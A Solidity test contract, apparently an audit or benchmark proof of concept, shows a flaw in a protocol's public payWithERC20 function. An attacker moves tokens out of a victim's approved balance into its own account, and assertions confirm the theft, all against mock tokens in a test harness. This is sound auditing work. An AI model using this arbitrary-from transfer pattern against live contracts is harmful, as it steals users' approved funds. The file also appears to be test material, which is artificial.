// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_580_L09_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address attacker = address(0xA11CE);

        // Normal setup: victim holds tokens and approves the protocol to spend them
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);

        // Register for impact measurement before funds move
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Attack: public payWithERC20 pulls from arbitrary fromAddress to arbitrary toAddress
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 500e18, victim, attacker);

        // Harmful outcome: victim loses, attacker gains
        assertEq(mockToken.balanceOf(attacker), 500e18, "attacker should gain");
        assertEq(mockToken.balanceOf(victim), 500e18, "victim should lose");
    }
}
